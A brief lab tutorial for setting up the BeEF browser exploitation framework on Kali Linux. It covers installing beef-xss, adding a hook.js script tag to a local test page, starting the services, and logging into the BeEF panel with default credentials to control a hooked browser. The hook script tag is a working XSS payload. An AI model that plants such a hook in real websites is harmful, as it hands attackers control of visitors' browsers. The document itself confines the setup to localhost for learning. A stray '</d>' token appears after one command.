# BeEF XSS Installation & Setup

## Step 1: Install BeEF
sudo apt install beef-xss

## Step 2: Create a test website
cd /var/www/html/
mousepad index.html
Include <script src="http://127.0.0.1:3000/hook.js"></script>

## Step 3: Run BeEF and Apache
sudo beef-xss </d>
sudo service apache2 start

## Step 4: Test hooked browser
- Open http://127.0.0.1/index.html
- Login to BeEF dashboard at http://127.0.0.1:3000/ui/panel
- Username: beef
- Password: kali
- Verify the hooked browser and try simple commands
